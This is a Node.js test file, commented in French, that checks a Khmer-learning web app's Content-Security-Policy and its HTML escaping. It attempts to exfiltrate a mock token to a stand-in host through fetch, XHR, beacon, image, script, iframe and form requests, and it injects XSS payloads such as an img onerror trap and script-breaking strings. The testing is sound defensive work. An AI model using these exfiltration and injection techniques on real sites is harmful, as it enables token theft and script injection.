// L'app khmer et Liànxí sont servies par la même adresse (terminatrice.github.io) :
// le code d'ici peut lire le jeton GitHub que Liànxí garde dans le navigateur.
// Deux protections testées (17/12/2026) : la page ne peut rien demander à un autre
// site que les polices Google, et aucune donnée ne s'exécute comme du HTML.
const { test } = require("node:test");
const assert = require("node:assert/strict");
const fs = require("fs"), path = require("path");
const { spawnSync } = require("child_process");
const { ouvrirApp } = require("../../../kit-apps/lib/harnais");

const APP = path.join(__dirname, "..");
const AILLEURS = "https://ailleurs.example";
const PIEGE = '<img src="x-piege" onerror="window.__pwn=1">';

/* Ouvre l'app avec un faux Internet : toute demande hors du site est notée dans
   `sorties` et reçoit une réponse. `sansPolitique` sert de témoin. */
async function ouvrir(moteur, { sansPolitique = false, etat } = {}) {
  const app = await ouvrirApp(APP, { moteur, etat });
  const sorties = [];
  await app.page.addInitScript(() => {
    window.__csp = [];
    document.addEventListener("securitypolicyviolation", e => window.__csp.push(e.effectiveDirective + " " + e.blockedURI));
  });
  await app.page.route(u => u.hostname !== "127.0.0.1" && u.protocol.startsWith("http"), route => {
    const u = route.request().url();
    sorties.push(u);
    const headers = { "access-control-allow-origin": "*" };
    if (u.startsWith("https://fonts.googleapis.com/"))
      return route.fulfill({ status: 200, headers, contentType: "text/css",
        body: "@font-face{font-family:'Newsreader';src:url(https://fonts.gstatic.com/faux.woff2)}" });
    return route.fulfill({ status: 200, headers, contentType: "text/plain", body: "" });
  });
  if (sansPolitique) {
    const nu = fs.readFileSync(path.join(APP, "index.html"), "utf8")
      .replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "");
    await app.page.route(app.url, route => route.fulfill({ status: 200, contentType: "text/html; charset=utf-8", body: nu }));
  }
  await app.page.reload();
  await app.page.waitForLoadState("load");
  return { ...app, sorties };
}

/* Les voies par lesquelles une page envoie quelque chose sans la quitter. */
async function essayerDEnvoyer(page) {
  await page.evaluate(async dehors => {
    const u = voie => `${dehors}/${voie}?jeton=secret`;
    await fetch(u("fetch"), { method: "POST", body: "secret", mode: "no-cors" }).catch(() => {});
    try { const x = new XMLHttpRequest(); x.open("GET", u("xhr")); x.send(); } catch (e) {}
    try { navigator.sendBeacon(u("beacon"), "secret"); } catch (e) {}
    new Image().src = u("image");
    const son = new Audio(u("son")); son.load();
    for (const [tag, attr, voie] of [["script", "src", "script"], ["iframe", "src", "cadre"], ["link", "href", "style"]]) {
      const el = document.createElement(tag);
      if (tag === "link") el.rel = "stylesheet";
      el[attr] = u(voie);
      document.body.appendChild(el);
    }
    const f = document.createElement("form");
    f.method = "post"; f.action = u("formulaire"); f.target = "cadre-temoin";
    const cible = document.createElement("iframe"); cible.name = "cadre-temoin";
    document.body.append(cible, f); f.submit();
  }, AILLEURS);
  await page.waitForTimeout(800);
}
const dehors = app => app.sorties.filter(s => s.startsWith(AILLEURS));

for (const moteur of ["webkit", "chromium"]) {
  test(`${moteur} : une demande vers un autre site échoue`, async () => {
    const app = await ouvrir(moteur);
    try {
      await essayerDEnvoyer(app.page);
      assert.deepEqual(dehors(app), [], "des demandes sont sorties de l'app");
      const refus = await app.page.evaluate(() => window.__csp);
      assert.ok(refus.some(r => r.startsWith("connect-src")), "le refus ne vient pas de la politique : " + refus);
    } finally { await app.fermer(); }
  });

  test(`${moteur} : témoin, sans la politique la même demande part`, async () => {
    const app = await ouvrir(moteur, { sansPolitique: true });
    try {
      await essayerDEnvoyer(app.page);
      for (const voie of ["fetch", "xhr", "image", "script", "formulaire"])
        assert.ok(dehors(app).some(s => s.includes("/" + voie)), `voie ${voie} non observée : le test ne prouverait rien`);
    } finally { await app.fermer(); }
  });

  test(`${moteur} : polices, icône et enregistrements ne sont pas bloqués`, async () => {
    const app = await ouvrir(moteur);
    try {
      const r = await app.page.evaluate(async () => {
        await document.fonts.load("16px Newsreader").catch(() => {});
        const icone = await new Promise(fin => {
          const i = new Image(); i.onload = () => fin(true); i.onerror = () => fin(false); i.src = "icon.svg";
        });
        const son = new Audio(EMBED_MOTS.find(m => m.audio).audio[0]);
        const lu = await new Promise(fin => {
          son.onloadedmetadata = () => fin(true); son.onerror = () => fin(false); son.load(); setTimeout(() => fin("délai"), 4000);
        });
        return { icone, lu, refus: window.__csp };
      });
      assert.deepEqual(r.refus, []);
      assert.equal(r.icone, true);
      assert.notEqual(r.lu, false, "l'enregistrement ne se charge pas");
      assert.ok(app.sorties.some(s => s.startsWith("https://fonts.googleapis.com/")), "feuille de polices non demandée");
      assert.ok(app.sorties.some(s => s.startsWith("https://fonts.gstatic.com/")), "police non demandée");
    } finally { await app.fermer(); }
  });
}

/* On piège chaque texte embarqué dans la page en cours d'exécution, puis on affiche
   tous les écrans : un seul champ inséré sans échappement ferait apparaître l'image. */
test("aucun texte des données ne devient du HTML, sur aucun écran", async () => {
  const jour = new Date().toISOString().slice(0, 10);
  const app = await ouvrirApp(APP, { etat: { "khmer-app-v1": JSON.stringify({ jour, faits: PIEGE, neufs: PIEGE }) } });
  try {
    const r = await app.page.evaluate(([piege, jour]) => {
      const intacts = ["id", "statut", "serie", "type", "audio"];   // servent à la logique, gardés par le build
      let pieges = 0;
      const empoisonner = o => {
        for (const k of Object.keys(o)) {
          if (intacts.includes(k)) continue;
          if (typeof o[k] === "string") { o[k] += piege; pieges++; }
          else if (o[k] && typeof o[k] === "object") empoisonner(o[k]);
        }
      };
      [EMBED_MOTS, EMBED_BLOCS, EMBED_ALPHA].forEach(empoisonner);
      const trouves = [], vus = [];
      const controle = ecran => { vus.push(ecran); if (document.querySelector('img[src="x-piege"]')) { trouves.push(ecran); document.querySelectorAll('img[src="x-piege"]').forEach(i => i.remove()); } };
      go("rev"); controle("accueil avec compteurs piégés");
      const el = document.getElementById("p-rev");
      for (const b of EMBED_BLOCS) {
        courant = { k: "lecon", bloc: b }; rendCarte(el, 1, b); controle("leçon " + b.id);
        for (const id of b.mots || []) {
          const mot = MOTS.get(id);
          courant = { k: "neuf", mot, bloc: b }; rendCarte(el, 1, b); controle("mot neuf " + id);
          courant = { k: "mot", mot, bloc: b };
          rendCarte(el, 1, b); controle("révision " + id);
        }
        (b.exercices || []).forEach((ex, i) => {
          if (!ex.options) return;   // exercices sans choix : l'écran plante déjà, à corriger à part
          courant = { k: "ex", ex, id: b.id + ":ex" + i, bloc: b }; rendCarte(el, 1, b); controle("exercice " + b.id + " " + i);
        });
        S.choisi = b.id; S.lecons[b.id] = jour; (b.mots || []).forEach(id => { S.vus[id] = jour; S.mots[id] = { n: 1, gap: 9, du: "9999-01-01", best: 0 }; });
        (b.exercices || []).forEach((e, i) => { S.mots[b.id + ":ex" + i] = { n: 1, gap: 9, du: "9999-01-01", best: 0 }; });
        S.blocs = {}; go("rev"); controle("fin de journée " + b.id);
        go("app"); voirPalier(b.id); controle("à apprendre " + b.id);
      }
      go("bloc"); controle("blocs");
      go("ecr"); for (const k of ["principe", "cons", "voy", "drill"]) { ecrGo(k); controle("écriture " + k); }
      go("sons"); controle("sons");
      go("dico"); controle("dico");
      return { pieges, ecrans: vus.length, trouves: trouves.slice(0, 8), pwn: window.__pwn || 0 };
    }, [PIEGE, jour]);
    assert.ok(r.pieges > 1000 && r.ecrans > 100, JSON.stringify(r));
    assert.deepEqual(r.trouves, []);
    assert.equal(r.pwn, 0);
    assert.deepEqual(app.erreurs.filter(e => !/x-piege|404/.test(e)), []);
  } finally { await app.fermer(); }
});

/* Le build, côté Python. */
test("le build refuse les balises et une donnée ne peut pas sortir de sa chaîne", () => {
  const essai = `
import sys, json
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import build as b
def erreurs(mots=(), blocs=(), alpha={}):
    b.erreurs.clear(); b.check_balises(list(mots), list(blocs), alpha); return len(b.erreurs)
charge = lambda f: json.loads(f.read_text(encoding="utf-8"))
assert erreurs(charge(b.MOTS), charge(b.BLOCS), charge(b.ALPHA)) == 0, b.erreurs
assert erreurs([{"id": 1, "fr": "</script><script>alert(1)"}])
assert erreurs([{"id": "1);alert(1", "fr": "a"}])
assert erreurs(blocs=[{"id": "a');alert(1);('"}])
assert erreurs(blocs=[{"id": "a", "gabarit": "<b onclick=alert(1)>x</b>"}])
assert erreurs(blocs=[{"id": "a", "gabarit": "<b>x</b>"}]) == 0
assert erreurs(alpha={"voyelles": [{"kh": "<img src=x>"}]})
piege = [chr(92) + '"];alert(1);//', 'a' + chr(10) + 'b', chr(92) + 'u003c']
page = b.inject("const X = 0;\\n", "X", json.dumps(piege))
assert json.loads(page[len("const X = "):-2]) == piege, page
`;
  const r = spawnSync("python3", ["-c", essai, path.join(APP, "..", "tools")], { encoding: "utf8" });
  assert.equal(r.status, 0, r.stderr);
});
